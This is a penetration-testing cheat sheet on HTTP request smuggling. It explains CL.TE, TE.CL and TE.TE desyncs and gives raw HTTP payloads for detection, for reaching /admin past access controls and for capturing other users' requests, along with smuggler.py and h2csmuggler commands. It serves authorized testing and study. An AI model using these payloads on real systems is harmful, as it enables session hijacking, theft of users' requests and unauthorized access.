# 📦 HTTP Request Smuggling

## Overview

HTTP Request Smuggling exploits discrepancies in how front-end (proxy/CDN) and back-end servers interpret HTTP request boundaries. This can allow attackers to hijack other users' requests, bypass security controls, and achieve XSS or cache poisoning.

---

## How It Works

HTTP/1.1 has two headers that specify body length:
- `Content-Length` (CL) – Number of bytes in body
- `Transfer-Encoding: chunked` (TE) – Body sent in chunks

When frontend and backend disagree on which to use → request smuggling.

---

## Types

### CL.TE (Frontend uses CL, Backend uses TE)

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

### TE.CL (Frontend uses TE, Backend uses CL)

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0


```

### TE.TE (Both use TE, but one is confused)

Obfuscate the Transfer-Encoding header:

```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding: CHUNKED
X-Transfer-Encoding: chunked
```

---

## Basic Detection (Time-Based)

### CL.TE Detection

```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

If the backend uses TE, it waits for the next chunk. If timeout = ~10s, likely vulnerable.

### TE.CL Detection

```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

---

## Exploiting to Bypass Access Controls

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 37
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Ignore: X
```

---

## Exploiting to Capture Other Users' Requests

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 129
Transfer-Encoding: chunked

0

POST /capture HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 200

search=
```

---

## Testing Tools

```bash
# smuggler.py – automated detection
python3 smuggler.py -u https://target.com

# Burp Suite HTTP Request Smuggler extension
# Install via BApp Store → "HTTP Request Smuggler"

# h2csmuggler – HTTP/2 smuggling
python3 h2csmuggler.py https://target.com "SMUGGLED REQUEST"
```

---

## Checklist

- [ ] Use Burp's "HTTP Request Smuggler" extension for automated detection
- [ ] Test CL.TE and TE.CL manually with Burp Repeater
- [ ] Disable "Update Content-Length" in Burp Repeater for manual testing
- [ ] Try TE header obfuscation (CHUNKED, x-chunked, etc.)
- [ ] Test for access control bypass to admin endpoints
- [ ] Test time-based detection (longer response = potential vuln)
- [ ] Test HTTP/2 downgrade smuggling

---

## References

- [PortSwigger HTTP Smuggling Labs](https://portswigger.net/web-security/request-smuggling)
- [PortSwigger Research Paper](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)
- [smuggler.py](https://github.com/defparam/smuggler)
- [HTTP/2 Request Smuggling](https://portswigger.net/research/http2)
